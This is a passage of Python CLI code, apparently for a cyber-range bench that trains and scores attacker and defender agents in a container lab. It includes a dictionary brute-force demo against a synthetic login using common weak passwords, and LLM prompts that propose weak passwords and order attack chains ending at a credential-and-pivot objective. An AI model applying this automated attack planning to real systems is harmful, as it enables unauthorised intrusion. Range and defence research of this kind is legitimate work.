                print(f"  {scenario['id']} run {rep + 1}/{args.reps}", flush=True)
            results["scenarios"][scenario["id"]] = {
                "level": scenario["level"],
                "measures": scenario["measures"],
                "runs": runs,
            }
            context[scenario["id"]] = summarise(runs)
    finally:
        if not args.keep_lab:
            lab("down", "-t", "1", check=False)

    meta = {
        "label": args.label,
        "defense": args.defense,
        "doctrine_version": doctrine["version"],
        "reps": args.reps,
        "seed": base_seed,
        "date": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds"),
        "context": context,
    }
    results["meta"] = meta
    results["board"] = score(doctrine, results)

    out = ROOT / "results" / f"{args.label}.json"
    out.parent.mkdir(exist_ok=True)
    out.write_text(json.dumps(results, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    return finish(doctrine, results, meta, args.baseline)


def cmd_score(args):
    doctrine = load_yaml(DOCTRINE)
    results = json.loads(Path(args.results).read_text(encoding="utf-8"))
    return finish(doctrine, results, results["meta"], args.baseline)


def cmd_compose(args):
    if args.real:
        print(f"Wrote {compose_file.write_real().relative_to(ROOT)}")
    else:
        print(f"Wrote {compose_file.write().relative_to(ROOT)}")
    return 0


def cmd_view(args):
    """Render the terrain map (the console, ARM-16) to a standalone HTML file."""
    from bench import console
    from lab.shared import topology

    out = (ROOT / args.out).resolve()
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(console.render_map(topology.TOPOLOGY), encoding="utf-8")
    print(f"Wrote {out.relative_to(ROOT)}")
    return 0


def cmd_catalogue(args):
    """Render the catalogue of combat methods and check it is sound (ARM-22, ADR-023)."""
    from bench.catalogue import load_catalogue

    sys.path.insert(0, str(REAL_ATTACKER))
    sys.path.insert(0, str(LAB / "attacker"))
    from toolkit import TOOLS  # noqa: E402

    cat = load_catalogue()
    scenario_ids = [s["id"] for s in load_yaml(SCENARIOS)["scenarios"]]
    real = ROOT / "bench" / "scenarios-real.yaml"
    if real.exists():
        scenario_ids += [s["id"] for s in load_yaml(real)["scenarios"]]
    tool_names = [t["function"]["name"] for t in TOOLS]

    by_tactic = {}
    for m in cat.methods():
        by_tactic.setdefault(m["tactic"], []).append(m)
    print("Catalogue of combat methods (ADR-023)\n")
    for tactic in sorted(by_tactic):
        print(f"  {tactic}")
        for m in by_tactic[tactic]:
            reqs = ", ".join(m.get("requires") or []) or "—"
            print(
                f"    {m['id']:<12} {m['name']:<42} [{m['layer']}]  "
                f"tools={','.join(m['tools'])}  train={m['training_ground']}  needs={reqs}"
            )
    problems = cat.check_integrity(scenario_ids, tool_names)
    print()
    if problems:
        for p in problems:
            print(f"  PROBLEM: {p}")
        return 1
    print(f"  sound: {len(cat.methods())} methods, {len(cat.tools())} tools, no problems")
    return 0


def cmd_capabilities(args):
    """The capability registry (ARM-86): every technique the army masters, attack and defence, as
    hand + posture or tactic + training ground + measure; fails when one cannot be trained."""
    from bench.capabilities import check, registry

    caps = registry()
    print("Capability registry (ARM-86)\n")
    for side in ("attack", "defence"):
        print(f"  {side}")
        for c in (c for c in caps if c.side == side):
            hand = ",".join(c.hand) if side == "attack" else c.hand
            print(
                f"    {c.id:<12} {c.name:<44} hand={hand:<10} {c.stance:<18} "
                f"train={c.training_ground:<22} measure={c.measure}"
            )
    problems = check(caps)
    print()
    for p in problems:
        print(f"  PROBLEM: {p}")
    if problems:
        return 1
    print(f"  sound: {len(caps)} capabilities, each trainable on its ground")
    return 0


def cmd_defense_catalogue(args):
    """Render the defender's catalogue and check it is sound (ARM-30, ADR-023 mirrored)."""
    from bench.defense import defender_competency, load_defense_catalogue

    cat = load_defense_catalogue()
    print("Catalogue of defensive methods (ADR-023, defender side)\n")
    for m in cat.methods():
        print(
            f"    {m['id']:<13} {m['name']:<22} [{m['layer']}]  agent={m['agent']:<9}"
            f"posture={m['posture']:<10} measure={m['measure']}  train={m['training_ground']}"
        )
    problems = cat.check_integrity()
    print()
    if problems:
        for p in problems:
            print(f"  PROBLEM: {p}")
        return 1
    print(f"  sound: {len(cat.methods())} methods, every one graded by a real measure\n")

    # Visible proof: a fully-defended run masters the postures; an undefended one masters none.
    defended = {m["measure"]: (1.0 if m["grade"] == "ratio" else 9.0) for m in cat.methods()}
    undefended = {m["measure"]: 0.0 for m in cat.methods()}
    mastered = [k for k, v in defender_competency(defended, cat).items() if v >= 0.7]
    none = [k for k, v in defender_competency(undefended, cat).items() if v >= 0.7]
    print(f"  defended run masters:   {', '.join(mastered) or '—'}")
    print(f"  undefended run masters: {', '.join(none) or '—'}")
    return 0


def cmd_liaisons(args):
    """Render the liaisons into the treasure's zone (ARM-74, ADR-028): the dual-homed hosts that
    bridge the perimeter, so a foothold on one can relay across it to the treasure. The pivot rides
    one of these. Derived from the real topology — the bridge the attack crosses is a bridge the
    terrain actually has."""
    from lab.shared import topology

    liaisons = topology.treasure_liaisons()
    zone = liaisons[0]["treasure_zone"] if liaisons else "?"
    print(f"Liaisons into the treasure ({zone}) — the bridges an attacker must ride (ARM-74)\n")
    for ligne in liaisons:
        outer = ", ".join(ligne["outer_zones"])
        note = "  (legitimate user, benign)" if ligne["role"] == "users" else ""
        print(f"    {ligne['host']:<8} [{ligne['role']:<11}]  from {outer:<12}{note}")
    footholds = {s.get("foothold") for s in _pivot_footholds()}
    ridden = sorted(b["host"] for b in liaisons if b["host"] in footholds)
    print()
    print(
        f"  {len(liaisons)} liaison(s); the pivot takes its foothold on: {', '.join(ridden) or '—'}"
    )
    return 0


def _pivot_footholds():
    """The real scenarios that name an explicit foothold host (the pivot tracks)."""
    if not REAL_SCENARIOS.exists():
        return []
    return [s for s in load_yaml(REAL_SCENARIOS)["scenarios"] if s.get("foothold")]


def cmd_defender_grades(args):
    """Grade each defense tier on the postures it demonstrated, from the captured runs, counting a
    posture only where its measure was eligible for the scenario (ARM-32)."""
    from bench.console_data import _load_episode_measures
    from bench.defense import load_defense_catalogue, load_scenario_measures, tier_competency

    cat = load_defense_catalogue()
    grades = tier_competency(_load_episode_measures(), cat, load_scenario_measures())
    if not grades:
        print("No captured runs to grade. Generate some with `python -m bench episode`.")
        return 0

    postures = [m["id"] for m in cat.methods()]
    print("Defender proficiency by tier (best demonstrated on an eligible ground)\n")
    print(f"    {'tier':<12} " + "  ".join(p.replace("D-", "") for p in postures))
    for tier in sorted(grades):
        cells = []
        for p in postures:
            v = grades[tier].get(p)
            cells.append("  —  " if v is None else f"{v:>4.2f}")
        print(f"    {tier:<12} " + "  ".join(cells))
    return 0


def cmd_explore(args):
    """Demonstrate proposer (a): search a login password space on a synthetic terrain (ADR-024).

    The engine drives the real attacker toolkit over an in-process terrain: it searches the
    password space, discovers the one that logs in, and the multi-seed gate promotes it.
    """
    sys.path.insert(0, str(LAB / "attacker"))
    from bench.explore import explore
    from toolkit import Toolkit  # noqa: E402

    secret = "hunter2"  # the terrain's weak account; the search must discover it

    class _Session:
        def send(self, line):
            return "OK" if line == f"LOGIN dave {secret}" else "login refused"

    def evaluate(candidate, seed):
        toolkit = Toolkit(lambda *a, **k: None, lambda host: _Session(), lambda host, port: True)
        reply = toolkit.run(
            "login", host="ws2", user=candidate["user"], password=candidate["password"]
        )
        return 1.0 if reply == "logged in" else 0.0

    space = {
        "user": ["dave"],
        "password": ["letmein", "s3cret", "hunter2", "000000", "password", "qwerty"],
    }
    result = explore(space, evaluate)
    print("Exploration — proposer (a), parameter search (ADR-024)\n")
    print("  method       T1110 Brute Force (login) on the synthetic terrain")
    print(f"  space        {len(space['password'])} passwords for user {space['user'][0]!r} on ws2")
    print(f"  evaluated    {result['tried']} candidates on the explore seed")
    best = result["best"]
    print(
        f"  discovered   password={best['password']!r}  (explore score {result['explore_score']})"
    )
    gate = result["validation"]
    print(f"  validation   {gate['seeds']} seeds, mean {gate['mean']}")
    print()
    if result["promoted"]:
        print("  PROMOTED: reproducible across seeds, would graduate to the catalogue")
    else:
        print("  REFUSED: the tactic did not survive the gate")
    return 0


def _elite_plan(args):
    """Proposer (c) over the catalogue: the elite LLM proposes an attack *chain*, the plan gate
    decides. The reasoning tier reads the methods and their prerequisites and returns an ordering;
    the engine checks it reaches the objective respecting the catalogue — the same gate proposer (b)
    searches with, now driven by reasoning instead of brute force.
    """
    from bench.catalogue import load_catalogue, validate_tactic
    from bench.explore import plan_reaches, required_methods
    from bench.proposer_llm import LLMProposer

    cat = load_catalogue()
    names = {m["id"]: m["name"] for m in cat.methods()}
    target = "T1213"
    required = sorted(required_methods(cat, target))
    prereqs = {m: cat.requires(m) for m in required if cat.requires(m)}

    goal = (
        f"Order these attacker methods into a valid chain that reaches {target} ({names[target]}) "
        f"on the lab range, respecting prerequisites — a method may run only after every method it "
        f"requires. Methods: {required}. Prerequisites: {prereqs}."
    )
    if args.fake:
        valid = ["T1552.001", "T1090.001", "T1213"]  # prerequisites before the objective
        proposer = LLMProposer(client=lambda prompt: json.dumps(valid))
    else:
        proposer = LLMProposer(model=args.model)

    print("Exploration — proposer (c), the elite plans the chain (ADR-024)\n")
    print(f"  model        {'fake (offline)' if args.fake else proposer.model}")
    print(f"  objective    {target} {names[target]}")
    try:
        proposed = proposer.propose(goal, ordered=True)
    except Exception as exc:  # noqa: BLE001 (report any endpoint failure plainly)
        print(f"  endpoint unreachable: {exc}")
        print("  start a local model (`ollama serve` + `ollama pull`) or pass --fake")
        return 1

    plan = [m for m in proposed if m in set(required)]
    print(f"  proposed     {' -> '.join(plan) if plan else '(no known methods)'}")
    gate = validate_tactic([1.0 if plan_reaches(cat, plan, target) else 0.0 for _ in range(3)])
    print(f"  validation   {gate['seeds']} seeds, mean {gate['mean']}\n")
    if gate["passed"]:
        print("  PROMOTED: the elite's chain reaches the objective, prerequisites respected")
    else:
        print("  REFUSED: the chain does not reach the objective under the catalogue")
    return 0


def cmd_elite(args):
    """Proposer (c): the elite's LLM proposes passwords; the same measured gate decides (ADR-024).

    The reasoning tier (an LLM, local via Ollama) proposes candidates; the engine runs them over
    the same synthetic login terrain as proposer (a) and promotes only what survives the gate.
    With --plan, the elite proposes the attack *chain* instead, decided by the plan gate.
    """
    if args.plan:
        return _elite_plan(args)

    sys.path.insert(0, str(LAB / "attacker"))
    from bench.catalogue import validate_tactic
    from bench.proposer_llm import LLMProposer
    from toolkit import Toolkit  # noqa: E402

    secret = "hunter2"  # the terrain's weak account; the elite must reason its way to it

    class _Session:
        def send(self, line):
            return "OK" if line == f"LOGIN dave {secret}" else "login refused"

    def evaluate(password, seed):
        toolkit = Toolkit(lambda *a, **k: None, lambda host: _Session(), lambda host, port: True)
        reply = toolkit.run("login", host="ws2", user="dave", password=password)
        return 1.0 if reply == "logged in" else 0.0

    if args.fake:
        proposer = LLMProposer(client=lambda prompt: '["letmein", "hunter2", "root"]')
    else:
        proposer = LLMProposer(model=args.model)

    goal = (
        "List common weak passwords to try first in a dictionary attack on an authorized lab "
        "account: everyday choices and well-known meme passwords such as the classic 'hunter2'."
    )
    print("Exploration — proposer (c), the elite's LLM reasoning (ADR-024)\n")
    print(f"  model        {'fake (offline)' if args.fake else proposer.model}")
    try:
        candidates = proposer.propose(goal)
    except Exception as exc:  # noqa: BLE001 (report any endpoint failure plainly)
        print(f"  endpoint unreachable: {exc}")
        print("  start a local model (`ollama serve` + `ollama pull`) or pass --fake")
        return 1

    print(f"  proposed     {candidates}")
    working = next((c for c in candidates if evaluate(c, 0) == 1.0), None)
    if working is None:
        print("\n  REFUSED: none of the proposed candidates logged in")
        return 0
    gate = validate_tactic([evaluate(working, s) for s in range(3)])
    print(f"  discovered   password={working!r}")
    print(f"  validation   {gate['seeds']} seeds, mean {gate['mean']}\n")
    print(
        "  PROMOTED: the elite's proposal survived the gate"
        if gate["passed"]
        else "  REFUSED: did not survive the gate"
    )
    return 0


def cmd_plan(args):
    """Demonstrate proposer (b): discover the attack chain through the catalogue (ADR-024).

    The engine searches the orderings of the methods that reach the objective and keeps the one
    that respects the catalogue's prerequisites — the chain is discovered, not hard-coded.
    """
    from bench.catalogue import load_catalogue
    from bench.explore import explore_plans, plan_reaches, required_methods

    cat = load_catalogue()
    names = {m["id"]: m["name"] for m in cat.methods()}
    target = "T1213"

    def evaluate(plan, seed):
        return 1.0 if plan_reaches(cat, plan, target) else 0.0

    result = explore_plans(cat, target, evaluate)
    print("Exploration — proposer (b), plan search (ADR-024)\n")
    print(f"  goal         {target} {names[target]}")
    print(f"  methods      {', '.join(sorted(required_methods(cat, target)))}")
    print(f"  evaluated    {result['tried']} orderings on the explore seed")
    chain = " -> ".join(f"{m}" for m in result["best"])
    print(f"  discovered   {chain}")
    gate = result["validation"]
    print(f"  validation   {gate['seeds']} seeds, mean {gate['mean']}")
    print()
    if result["promoted"]:
        print("  PROMOTED: a valid chain, reproducible across seeds")
    else:
        print("  REFUSED: no ordering reached the goal")
    return 0


def cmd_promote(args):
    """Validate a method on the REAL terrain across seeds and graduate it to the playbook (ADR-024).

    Explore synthetic, validate real: the tactic is measured on real services across several seeds,
    and promoted into the playbook only if it survives the multi-seed gate.
    """
    from bench.catalogue import load_catalogue
    from bench.promote import method_reached, playbook_entry, write_playbook

    scenarios = load_yaml(REAL_SCENARIOS)["scenarios"]
    scenario = next(s for s in scenarios if s["id"] == args.scenario)
    cat = load_catalogue()
    cat.method(args.method)  # fail early if the method is not in the catalogue

    lab = RealLab(args.engine, caldera=False, enforce=False, sense=False, trap=False)
    real_prepare_runtime()
    print(f"Validating {args.method} on the REAL terrain ({args.engine})…", flush=True)
    compose_file.write_real()
    base_seed = args.seed if args.seed is not None else secrets.randbelow(10**6)
    scores = []
    try:
        for rep in range(args.reps):
            episode = real_one_episode(lab, scenario, base_seed + rep, "none", args.settle)
            reached = method_reached(episode["groundtruth"], args.method)
            scores.append(1.0 if reached else 0.0)
            print(
                f"  seed {base_seed + rep}: {'landed ' + args.method if reached else 'failed'}",
                flush=True,
            )
    finally:
        if not args.keep_lab:
            lab.down()

    entry = playbook_entry(
        args.method, cat, terrain="real", scores=scores, min_seeds=args.min_seeds
    )
    print(
        f"\n  {entry['method']} {entry['name']} on the real terrain: "
        f"{entry['seeds']} seeds, proficiency {entry['proficiency']}"
    )
    if entry["promoted"]:
        path = ROOT / "bench" / "playbooks.yaml"
        write_playbook(path, entry)
        print(f"  PROMOTED → written to {path.relative_to(ROOT)} (graduate it in a reviewed PR)")
    else:
        print("  REFUSED: did not survive the gate; nothing graduated")
    return 0


def cmd_console_data(args):
    """Write the console's competency snapshot (catalogue, playbook, roster, assault) as JSON."""
    from bench.console_data import SNAPSHOT_PATH, render_snapshot

    SNAPSHOT_PATH.write_text(render_snapshot(), encoding="utf-8")
    print(f"wrote {SNAPSHOT_PATH}")
    return 0


def cmd_campaign(args):
    """Close the loop: a unit discovers and trains the competencies it lacks for an objective,
    until it can mount the assault itself (ADR-024, ADR-023)."""
    from bench.campaign import run_campaign
    from bench.catalogue import load_catalogue
    from bench.competency import CompetencySheet
    from bench.escalation import load_roster

    cat = load_catalogue()
    names = {m["id"]: m["name"] for m in cat.methods()}
    roster = {u.unit: u for u in load_roster(ROOT / "bench" / "roster.yaml")}
    unit = roster.get(args.unit) or CompetencySheet(args.unit)

    plan = None
    if args.elite:
        from bench.explore import required_methods
        from bench.proposer_llm import LLMProposer

        required = sorted(required_methods(cat, args.objective))
        prereqs = {m: cat.requires(m) for m in required if cat.requires(m)}
        goal = (
            f"Order these attacker methods into a valid chain that reaches {args.objective} "
            f"on the lab range, respecting prerequisites. Methods: {required}. "
            f"Prerequisites: {prereqs}."
        )
        if args.fake:
            proposer = LLMProposer(
                client=lambda prompt: json.dumps(["T1552.001", "T1090.001", "T1213"])
            )
        else:
            proposer = LLMProposer(model=args.model)
        try:
            plan = proposer.propose(goal, ordered=True)
        except Exception as exc:  # noqa: BLE001 (report the endpoint failure plainly)
            print(f"  elite endpoint unreachable: {exc}")
            print("  start a local model (`ollama serve` + `ollama pull`) or pass --fake")
            return 1

    result = run_campaign(args.objective, unit, cat, plan=plan)

    print(f"Campaign: {args.unit!r} aims for {args.objective} {names.get(args.objective, '')}\n")
    print(f"  plan source: {result['source']}" + (f"  {' -> '.join(plan)}" if plan else ""))
    print(f"  required:    {', '.join(result['required'])}")
    print(f"  gaps before: {', '.join(result['gaps_before']) or '—'}")
    if result["promoted"]:
        chain = " -> ".join(result["chain"])
        print(f"  validated the chain {chain} → trained on {', '.join(result['trained'])}")
    else:
        print("  no chain was validated")
    print(f"  gaps after:  {', '.join(result['gaps_after']) or '—'}")
    print()
    if result["covered"]:
        print(f"  CLOSED: {args.unit!r} can now mount the assault on {args.objective} itself")
    else:
        print("  still a gap — nothing was learned")
    return 0


def cmd_assault(args):
    """Mount an assault on an objective: each method goes to the lowest rank that masters it,
    escalating to the elite for the hard parts (ADR-023)."""
    from bench.catalogue import load_catalogue
    from bench.escalation import assault, load_roster
    from bench.explore import required_methods

    cat = load_catalogue()
    names = {m["id"]: m["name"] for m in cat.methods()}
    roster = load_roster(ROOT / "bench" / "roster.yaml")
    required = sorted(required_methods(cat, args.objective))
    result = assault(required, roster)
    escalated = dict(result["escalations"])

    print(f"Assault on {args.objective} {names.get(args.objective, '')} (ADR-023)\n")
    print(f"  roster: {', '.join(u.unit for u in roster)}\n")
    for method in required:
        who = result["assignments"][method] or "NOBODY"
        tag = "  (escalated)" if method in escalated else ""
        print(f"    {method:<12} {names.get(method, ''):<40} -> {who}{tag}")
    print()
    if result["covered"]:
        print("  COVERED: the chain is within the army's competence")
    else:
        gaps = ", ".join(result["uncovered"])
        print(f"  GAP: no unit masters {gaps} — a new competency to discover and train")
    return 0


def cmd_train(args):
    """Train a unit on the playbook: its competency grows toward the mastered level (ADR-023)."""
    from bench.competency import CompetencySheet, load_sheets, save_sheets, train_on_playbook
    from bench.promote import read_playbook

    playbook = read_playbook(ROOT / "bench" / "playbooks.yaml")
    if not playbook:
        print("The playbook is empty — promote a tactic first (bench promote).")
        return 1
    sheets_path = ROOT / "bench" / "sheets.jsonl"
    sheets = load_sheets(sheets_path) if sheets_path.exists() else {}
    sheet = sheets.get(args.unit) or CompetencySheet(args.unit)
    before = sheet.mastered()

    for _ in range(args.rounds):
        train_on_playbook(sheet, playbook)
    sheets[args.unit] = sheet
    save_sheets(sheets_path, sheets)

    print(f"Training {args.unit!r} on the playbook ({len(playbook)} graduated tactics)\n")
    for entry in playbook:
        print(
            f"  {entry['method']} {entry['name']:<28} proficiency "
            f"{sheet.proficiency_of(entry['method'])}"
        )
    print(f"\n  mastered before: {', '.join(before) or '—'}")
    print(f"  mastered after:  {', '.join(sheet.mastered()) or '—'}")
    return 0


def cmd_episode(args):
    """Capture each scenario once, whole, for the console to replay (ARM-18, ARM-20)."""
    if args.terrain == "real":
        return cmd_episode_real(args)
    if args.defense in ("guard", "vanguard"):
        raise SystemExit(f"--defense {args.defense} is real-terrain only; add --terrain real")
    scenarios = load_yaml(SCENARIOS)["scenarios"]
    if args.scenario:
        scenarios = [s for s in scenarios if s["id"] in args.scenario]
    else:
        scenarios = [s for s in scenarios if not s.get("release_only")]

    model = build_model() if any(s.get("driver") == "ai" for s in scenarios) else None
    lab = Lab(args.engine)
    prepare_runtime()
    print(f"Starting the lab ({args.engine}, settings from {env_file().name})…", flush=True)
    lab("up", "-d", "--remove-orphans")
    if args.defense == "none":
        lab("stop", "-t", "1", "defender")
    time.sleep(2.0)

    seed = args.seed if args.seed is not None else secrets.randbelow(10**6)
    out_dir = ROOT / "episodes"
    out_dir.mkdir(exist_ok=True)
    written = []
    try:
        for scenario in scenarios:
            episode = one_episode(lab, scenario, seed, args.defense, args.settle, model)
            path = out_dir / f"{args.defense}-{scenario['id']}.json"
            path.write_text(
                json.dumps(episode, indent=2, ensure_ascii=False) + "\n", encoding="utf-8"
            )
            written.append(path.name)
            print(f"  wrote episodes/{path.name}", flush=True)
    finally:
        if not args.keep_lab:
            lab("down", "-t", "1", check=False)
    print(f"Wrote {len(written)} episode(s) to episodes/")
    return 0


def cmd_general(args):
    """The terminal général (ARM-84, ADR-030): state an objective, approve or reject the escalated
    orders at the prompt; every order and decision lands on hq's board, as in the console."""
    from bench.general import model_planner

    if args.plan:
        scripted = [o.strip() for o in args.plan.split(",") if o.strip()]

        def plan(objective, catalogue):
            return scripted
    else:
        model = build_model()
        plan = model_planner(
            lambda prompt: model([{"role": "user", "content": prompt}], [])["content"]
        )

    try:
        return _general_loop(args, plan)
    except ValueError as exc:
        print(f"général refusé : {exc}", file=sys.stderr)
        return 2
    except KeyboardInterrupt:
        print("\nFin de la session du général.")
        return 130


def _general_loop(args, plan):
    from bench.banner import launch_banner
    from bench.command import OrderLevel
    from bench.general import CommandFile, HqBoard, load_orders, repl, watch_guards
    from lab.shared.settings import require

    env = settings_environ()
    print(launch_banner())
    repl(
        read=input,
        write=print,
        plan=plan,
        orders=load_orders(),
        board=HqBoard(args.hq),
        operator=args.operator,
        threshold=OrderLevel[args.threshold],
        execute=CommandFile(args.command_file),
        watch=watch_guards(args.events_dir, wait_s=require("GENERAL_GUARD_WAIT_S", float, env)),
        budget_s=require("GENERAL_REACTIVITY_BUDGET_S", float, env),
    )
    return 0


def cmd_autonomy(args):
    """Autonomy under intermittent signal (ARM-91): read the implant's journal and report how
    much of its blackout it kept operating, cut off from command."""
    from bench.autonomy import autonomy, format_autonomy

    path = Path(args.journal)
    if not path.exists():
        print(f"no implant journal at {path}", file=sys.stderr)
        return 2
    journal = [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line]
    print(format_autonomy(autonomy(journal)))
    return 0


def cmd_capacity(args):
    """Information capacity (ARM-92): read the implant's journal and report how much it stored
    and carried out across the command blackout."""
    from bench.capacity import format_capacity, information_capacity

    path = Path(args.journal)
    if not path.exists():
        print(f"no implant journal at {path}", file=sys.stderr)
        return 2
    journal = [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line]
    print(format_capacity(information_capacity(journal), budget=args.budget))
    return 0


def cmd_correlate(args):
    """Correlation (ARM-94): read the patrols' flow events and report hq's picture of the in-lab
    flows — which were seen from both ends (confirmed) and which from only one (a half)."""
    from bench.fusion import correlate, format_correlation

    events = read_jsonl(Path(args.events))
    print(format_correlation(correlate(events)))
    return 0


def cmd_fusion(args):
    """Intelligence fusion step one (ARM-93): read the implant's journal and report hq's
    reconstituted picture — what it saw live against what it pieced together from the blackout."""
    from bench.fusion import format_fusion, reconstitute

    path = Path(args.journal)
    if not path.exists():
        print(f"no implant journal at {path}", file=sys.stderr)
        return 2
    journal = [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line]
    print(format_fusion(reconstitute(journal)))
    return 0


def cmd_fuse(args):
    """The fusion payoff (ARM-95): read the implant's journal and the patrols' flow events and
    report hq's fused picture — a confirmed flow raises the implant's partial fragments."""
    from bench.fusion import format_fuse, fuse

    journal_path = Path(args.journal)
    if not journal_path.exists():
        print(f"no implant journal at {journal_path}", file=sys.stderr)
        return 2
    journal = [
        json.loads(line) for line in journal_path.read_text(encoding="utf-8").splitlines() if line
    ]
    events = read_jsonl(Path(args.events))
    print(format_fuse(fuse(journal, events, args.host)))
    return 0


def cmd_emit(args):
    """Stream a captured episode to hq as a live run (ARM-44), paced by its own
    timestamps, so the console can watch a real run unfold on the live surface."""
    import urllib.request
    from urllib.parse import urlencode

    from bench.emit import emit_episode, finish_payload, run_id

    episode = json.loads(Path(args.episode).read_text(encoding="utf-8"))
    base = args.hq.rstrip("/")
    rid = run_id(episode)
    query = urlencode({"scenario": episode["scenario"], "defense": episode["defense"]})
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def post(event):
        req = urllib.request.Request(
            f"{base}/v1/runs/{rid}/events?{query}",
            data=json.dumps(event).encode("utf-8"),
            headers={"Content-Type": "application/json"},
        )
        opener.open(req).read()

    def finish():
        # Carry the run's outcome and the intruder's archetype, so the général's roll-up shows
        # how the run ended and whom it faced, not only its event counts.
        payload = json.dumps(finish_payload(episode)).encode("utf-8")
        req = urllib.request.Request(
            f"{base}/v1/runs/{rid}/finish",
            data=payload,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        opener.open(req).read()

    count = emit_episode(episode, post, finish, speed=args.speed)
    print(f"emitted {count} events to {base} as run {rid}")
    return 0


def cmd_episode_real(args):
    """Capture each real-terrain scenario once, whole, for the console to replay (ARM-20).

    The same capture as the synthetic episode, over the real OpenSSH / PostgreSQL / nginx
    terrain: the console then replays a real attack, not its imitation. Written to
    episodes/real-<defense>-<scenario>.json so a real capture never overwrites a synthetic one.
    """
    scenarios = load_yaml(REAL_SCENARIOS)["scenarios"]
    if args.scenario:
        scenarios = [s for s in scenarios if s["id"] in args.scenario]
    else:
        # The Caldera adversary is release-only (ADR-010): never part of a default capture.
        scenarios = [s for s in scenarios if s.get("driver") != "caldera"]

    lab = RealLab(
        args.engine,
        caldera=any(s.get("driver") == "caldera" for s in scenarios),
        enforce=args.defense in ("guard", "vanguard", "sentinel"),
        sense=args.defense == "sentinel",
        trap=args.defense != "none",
    )
    real_prepare_runtime()
    print(f"Starting the REAL terrain ({args.engine}, {env_file().name})…", flush=True)
    compose_file.write_real()
    seed = args.seed if args.seed is not None else secrets.randbelow(10**6)
    out_dir = ROOT / "episodes"
    out_dir.mkdir(exist_ok=True)
    written = []
    try:
        for scenario in scenarios:
            episode = real_one_episode(lab, scenario, seed, args.defense, args.settle)
            path = out_dir / f"real-{args.defense}-{scenario['id']}.json"
            path.write_text(
                json.dumps(episode, indent=2, ensure_ascii=False) + "\n", encoding="utf-8"
            )
            written.append(path.name)
            print(f"  wrote episodes/{path.name}", flush=True)
    finally:
        if not args.keep_lab:
            lab.down()
    print(f"Wrote {len(written)} real episode(s) to episodes/")
    return 0


def finish(doctrine, results, meta, baseline_path):
    tolerance = doctrine["regression_tolerance"]
    board = score(doctrine, results)
    comparison = None
    if baseline_path:
        baseline = json.loads(Path(baseline_path).read_text(encoding="utf-8"))
        try:
            comparison = compare(doctrine, results, baseline)
        except ValueError as exc:
            print(f"Cannot compare with {baseline_path}: {exc}", file=sys.stderr)
            return 2
    report = render_report(board, meta, comparison, tolerance)
    path = ROOT / "reports" / f"{meta['label']}.md"
    path.parent.mkdir(exist_ok=True)
    path.write_text(report, encoding="utf-8")
    print(report)
    print(f"Report written to {path.relative_to(ROOT)}")
    if comparison and any(refused(comparison, tolerance)):
        return 1
    return 0


def add_general_arguments(parser):
    """The options of the terminal général, shared by `bench general` and `shu` (ARM-107)."""
    parser.add_argument("--hq", default="http://localhost:8081", help="hq base URL")
    parser.add_argument(
        "--operator", default="general-terminal", help="the human général's name on hq's board"
    )
    parser.add_argument(
        "--threshold",
        choices=["OBSERVE", "CONTAIN", "MANEUVER", "DOCTRINE"],
        default="MANEUVER",
        help="first order level that needs a human (ADR-029)",
    )
    parser.add_argument(
        "--plan", help="offline: this strategy (order or order:target, comma-separated), no model"
    )
    parser.add_argument(
        "--command-file",
        default=str(REAL_LAB / "runtime-real" / "control" / compose_file.COMMAND_FILE),
        help="where the guards read the général's orders (ADR-031)",
    )
    parser.add_argument(
        "--events-dir",
        default=str(REAL_LAB / "runtime-real" / "events"),
        help="where the guards report the orders they enforced (ARM-87)",
    )


def build_parser():
    parser = argparse.ArgumentParser(prog="bench")
    sub = parser.add_subparsers(dest="command", required=True)

    run = sub.add_parser("run", help="replay the scenarios in the lab")
    run.add_argument(
        "--defense",
        choices=["none", "reference", "guard", "vanguard", "sentinel"],
        default="reference",
    )
    run.add_argument(
        "--terrain",
        choices=["synthetic", "real"],
        default="synthetic",
        help="synthetic lab (CI gate) or the real-services terrain (ADR-009)",
    )
    run.add_argument("--engine", choices=sorted(ENGINES), default="docker")
    run.add_argument("--reps", type=int, default=30)
    run.add_argument("--label", required=True)
    run.add_argument("--scenario", action="append", help="only this scenario (repeatable)")
    run.add_argument("--seed", type=int, help="first seed (random by default)")
    run.add_argument("--settle", type=float, default=2.0, help="seconds to wait after the attack")
    run.add_argument("--baseline", help="results of the previous version")
    run.add_argument("--keep-lab", action="store_true", help="leave the lab running")
    run.add_argument("--release", action="store_true", help="include release-only (AI) scenarios")
    run.add_argument(
        "--adversary",
        choices=["builtin", "caldera"],
        default="builtin",
        help="real terrain only: 'caldera' runs the release-only MITRE Caldera track (ADR-010)",
    )
    run.set_defaults(func=cmd_run)

    sc = sub.add_parser("score", help="re-score a results file")
    sc.add_argument("results")
    sc.add_argument("--baseline")
    sc.set_defaults(func=cmd_score)

    co = sub.add_parser("compose", help="regenerate the compose file from the topology")
    co.add_argument("--real", action="store_true", help="the real terrain (lab/real/compose.yaml)")
    co.set_defaults(func=cmd_compose)

    vi = sub.add_parser("view", help="render the terrain map (console) to a standalone HTML file")
    vi.add_argument(
        "--out", default="reports/terrain.html", help="output HTML path (repo-relative)"
    )
    vi.set_defaults(func=cmd_view)

    ca = sub.add_parser("catalogue", help="render the catalogue of combat methods and check it")
    ca.set_defaults(func=cmd_catalogue)

    ex = sub.add_parser("explore", help="proposer (a): search a tactic on a synthetic terrain")
    ex.set_defaults(func=cmd_explore)

    pl = sub.add_parser("plan", help="proposer (b): discover the attack chain via the catalogue")
    pl.set_defaults(func=cmd_plan)

    pr = sub.add_parser("promote", help="validate a method on the real terrain and graduate it")
    pr.add_argument("--scenario", default="RR2-password-guessing", help="real training ground")
    pr.add_argument("--method", default="T1110", help="catalogue method to validate")
    pr.add_argument("--reps", type=int, default=3, help="real seeds to validate across")
    pr.add_argument("--min-seeds", type=int, default=3, help="gate: minimum seeds to promote")
    pr.add_argument("--seed", type=int, help="base seed (random by default)")
    pr.add_argument("--settle", type=float, default=2.0, help="seconds to wait after each attack")
    pr.add_argument("--engine", choices=sorted(ENGINES), default="docker")
    pr.add_argument("--keep-lab", action="store_true", help="leave the real terrain running")
    pr.set_defaults(func=cmd_promote)

